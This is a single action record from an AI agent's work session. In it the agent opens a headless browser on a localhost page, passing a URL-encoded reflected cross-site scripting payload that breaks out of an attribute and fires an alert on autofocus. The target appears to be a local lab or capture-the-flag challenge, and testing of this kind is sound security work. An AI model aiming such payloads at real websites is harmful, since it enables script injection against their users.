# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, headless mode auto-dismisses alert dialog; if still timeout, will switch to eval-based alert override approach","directly_call_identifier":"browser_open_xss_payload_fresh","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":10,"url":"http://127.0.0.1:32834/page?name=%22+onfocus%3Dalert%28%27X%27%2B%27SS%27%29+autofocus+x%3D%22"}}
```

